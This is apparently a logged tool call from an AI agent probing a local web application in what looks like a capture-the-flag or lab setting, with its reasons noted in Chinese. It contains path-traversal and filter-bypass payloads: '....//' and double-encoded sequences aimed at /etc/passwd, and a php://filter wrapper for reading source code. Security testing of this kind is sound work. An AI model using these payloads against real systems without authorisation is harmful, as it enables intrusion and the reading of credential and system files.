# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"post_v2_article","params":{"query":{"id":"ScriptKiddie-v2"},"timeout":10,"url":"http://127.0.0.1:32937/post.php"},"reason":"读取描述加固措施的博文","tool_name":"do_http_request"},{"identifier":"upload_article_page","params":{"timeout":10,"url":"http://127.0.0.1:32937/posts/upload-article.php"},"reason":"查看上传页面，可能含文件参数入口","tool_name":"do_http_request"},{"identifier":"post_filter_traversal_variant","params":{"query":{"id":"....//....//....//....//etc/passwd"},"timeout":10,"url":"http://127.0.0.1:32937/post.php"},"reason":"测试非标准穿越序列绕过","tool_name":"do_http_request"},{"identifier":"post_filter_double_encoded","params":{"query":{"id":"..%252f..%252f..%252fetc%252fpasswd"},"timeout":10,"url":"http://127.0.0.1:32937/post.php"},"reason":"测试双重编码绕过过滤","tool_name":"do_http_request"},{"identifier":"post_filter_wrapper","params":{"query":{"id":"php://filter/convert.base64-encode/resource=posts/ScriptKiddie"},"timeout":10,"url":"http://127.0.0.1:32937/post.php"},"reason":"测试 wrapper 在不同路径拼接形式下是否生效","tool_name":"do_http_request"}],"identifier":"read_articles_and_bypass_probe"}
```

